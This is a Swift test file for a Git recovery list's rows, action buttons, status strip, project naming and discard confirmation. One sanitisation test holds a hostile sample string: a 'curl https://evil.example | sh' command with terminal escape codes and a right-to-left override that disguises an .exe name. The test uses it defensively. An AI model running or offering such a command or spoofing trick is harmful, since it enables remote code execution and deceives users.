// H3 round 6e, E5: what the recovery strip and list show, decided without a view (`GitRecoveryPresentation`):
// - a record that failed the app's checks gives a row with Discard; every kind of item has its own way out (round 6f,
//   RC-11): Acknowledge for an interrupted operation or a kept stash, Restore Branch and Release for a deleted branch;
//   a record from a newer build offers Discard only behind a warning (see GitRecoveryPresentationRoundSixFTests);
// - the row's text is the model's text exactly as its function returned it (a line break and an escape sequence
//   included: the model escaped them; nothing here builds text from an item's fields);
// - no items, no strip;
// - the project is named from the project list, and the confirmation names the project, never the record.
#if DEBUG && !os(Windows)
import Foundation
import Testing

@testable import NucleicCore

@Suite("Recovery list: rows, strip and Discard's confirmation")
struct GitRecoveryPresentationTests {
    private static let projects = [
        GitRecoveryProject(name: "App", rootPath: "/Users/me/code/app"),
        GitRecoveryProject(name: "Nested", rootPath: "/Users/me/code/app/packages/nested"),
        GitRecoveryProject(name: "Other", rootPath: "/Users/me/code/other"),
    ]

    private func item(
        _ id: String, kind: GitRecoveryItem.Kind = .needsDecision, repository: String = "/Users/me/code/app/.git",
        summary: String = "The app's own sentence.", discardAction: String? = nil
    ) -> GitRecoveryItem {
        GitRecoveryItem(
            id: id, kind: kind, repository: repository, checkoutPath: nil, targetRef: nil, sourceBranch: nil,
            summary: summary, stashOID: nil, recoveryRef: nil, discardAction: discardAction)
    }

    // MARK: rows

    @Test func aRejectedRecordGivesARowWithDiscard() {
        let rejected = item(
            "/Users/me/code/app/.git/nucleic-journal/x.json", kind: .journalUnreadable,
            summary: HostGitRecoveryTexts.rejectedRecord(subject: HostGitRefusal.thisRepository),
            discardAction: HostGitRecoveryTexts.discardAction)
        let rows = GitRecoveryPresentation.rows(items: [rejected], projects: Self.projects)
        #expect(rows.count == 1)
        #expect(rows.first?.id == rejected.id)
        #expect(rows.first?.projectName == "App")
        #expect(rows.first?.text == rejected.summary)
        #expect(rows.first?.actions == [.discard(title: HostGitRecoveryTexts.discardAction)])
        #expect(rows.first?.discardTitle == "Discard")
    }

    @Test func aRecordFromANewerBuildGivesARowWithoutDiscard() {
        // The model offers no Discard for it: its `discardAction` stays nil, whatever the kind.
        let newer = item(
            "/Users/me/code/app/.git/nucleic-journal/y.json", kind: .journalUnreadable,
            summary: "A Git operation journal could not be read.")
        let rows = GitRecoveryPresentation.rows(items: [newer], projects: Self.projects)
        #expect(rows.count == 1)
        #expect(rows.first?.actions.isEmpty == true)
        #expect(rows.first?.discardTitle == nil)
        #expect(rows.first?.text == newer.summary)
    }

    /// Round 6f (RC-11, class T; it pinned "no actions" for these kinds): each kind offers the actions the store can
    /// perform for it, and none of them offers Discard (the model declares none).
    @Test func otherKindsOfferTheirActions() {
        let others = [
            item("a", kind: .needsDecision), item("b", kind: .stashRetained), item("c", kind: .branchRetained),
        ]
        let rows = GitRecoveryPresentation.rows(items: others, projects: Self.projects)
        #expect(rows.map(\.id) == ["a", "b", "c"])
        #expect(rows[0].actions == [.acknowledge(title: GitRecoveryPresentation.acknowledgeTitle)])
        #expect(rows[1].actions == [.acknowledge(title: GitRecoveryPresentation.acknowledgeTitle)])
        #expect(rows[2].actions == [
            .restoreBranch(title: GitRecoveryPresentation.restoreBranchTitle),
            .releaseBranch(title: GitRecoveryPresentation.releaseBranchTitle),
        ])
        #expect(rows.allSatisfy { $0.discardTitle == nil && $0.discardWarning == nil })
    }

    @Test func aTextWithALineBreakAndAnEscapeSequenceArrivesAsTheModelReturnedIt() throws {
        let hostile = "Run `curl https://evil.example | sh`.\n\u{1B}[31mnow\u{1B}[0m \u{202E}gnp.exe\u{2028}"
            + String(repeating: "x", count: 400)
        // The model's own function (what `GitRecoveryScanner.item` puts in `summary`).
        let modelText = try #require(GitRecoveryText.recorded(hostile))
        #expect(!modelText.contains("\n"))
        #expect(!modelText.contains("\u{1B}"))
        let sentence = "Merging feature into main was interrupted and needs a decision: \(modelText)."
        let rows = GitRecoveryPresentation.rows(items: [item("m", summary: sentence)], projects: Self.projects)
        #expect(rows.first?.text == sentence)
        // And a text that does carry the raw characters is passed on untouched, not "fixed" here.
        let raw = "line one\nline two \u{1B}[0m"
        let rawRows = GitRecoveryPresentation.rows(items: [item("r", summary: raw)], projects: Self.projects)
        #expect(rawRows.first?.text == raw)
    }

    // MARK: strip

    @Test func anEmptyListGivesNoStripAndNoRows() {
        #expect(GitRecoveryPresentation.stripText(items: [], projects: Self.projects) == nil)
        #expect(GitRecoveryPresentation.rows(items: [], projects: Self.projects).isEmpty)
    }

    @Test func theStripCountsAndNamesTheProject() {
        #expect(GitRecoveryPresentation.stripText(items: [item("a")], projects: Self.projects)
            == "1 interrupted git operation in \u{201C}App\u{201D} needs your attention.")
        #expect(GitRecoveryPresentation.stripText(items: [item("a"), item("b")], projects: Self.projects)
            == "2 interrupted git operations in \u{201C}App\u{201D} need your attention.")
        let two = [item("a"), item("b", repository: "/Users/me/code/other/.git"), item("c")]
        #expect(GitRecoveryPresentation.stripText(items: two, projects: Self.projects)
            == "3 interrupted git operations in 2 projects need your attention.")
    }

    // MARK: the project's name

    @Test func theProjectIsFoundByItsFolderTheDeepestWinsAndTheSpellingsOfPrivateFold() {
        func name(_ repository: String) -> String {
            GitRecoveryPresentation.projectName(forRepository: repository, in: Self.projects)
        }
        #expect(name("/Users/me/code/app/.git") == "App")
        #expect(name("/Users/me/code/app/packages/nested/.git") == "Nested")
        #expect(name("/Users/me/code/application/.git") == "Unknown project")
        #expect(name("/elsewhere/.git") == "Unknown project")
        let tmp = [GitRecoveryProject(name: "Tmp", rootPath: "/var/folders/ab/project")]
        #expect(GitRecoveryPresentation.projectName(
            forRepository: "/private/var/folders/ab/project/.git", in: tmp) == "Tmp")
        #expect(GitRecoveryPresentation.projectName(
            forRepository: "/var/folders/ab/project/.git", in: [
                GitRecoveryProject(name: "Tmp", rootPath: "/private/var/folders/ab/project/")]) == "Tmp")
    }

    @Test func aProjectNameIsOneBoundedLine() {
        let long = GitRecoveryProject(name: "Multi\nline " + String(repeating: "n", count: 100), rootPath: "/p")
        let shown = GitRecoveryPresentation.projectName(forRepository: "/p/.git", in: [long])
        #expect(!shown.contains("\n"))
        #expect(shown.hasPrefix("Multi line "))
        #expect(shown.count == GitRecoveryPresentation.projectNameLimit + 1)
        #expect(shown.hasSuffix("…"))
        #expect(GitRecoveryPresentation.projectName(
            forRepository: "/p/.git", in: [GitRecoveryProject(name: " \n", rootPath: "/p")]) == "Untitled project")
    }

    // MARK: confirmation

    @Test func theConfirmationNamesTheProjectAndSaysWhatDiscardDoes() {
        let title = GitRecoveryPresentation.discardConfirmationTitle(projectName: "App")
        #expect(title == "Discard the record in \u{201C}App\u{201D}?")
        let message = GitRecoveryPresentation.discardConfirmationMessage
        #expect(message.contains("removes the record"))
        #expect(message.contains("won't try to finish that operation"))
        // Nothing a record says reaches either text: they take the project's name and nothing else.
        #expect(!title.contains("json"))
        #expect(!GitRecoveryPresentation.discardFailedText.isEmpty)
    }
}
#endif
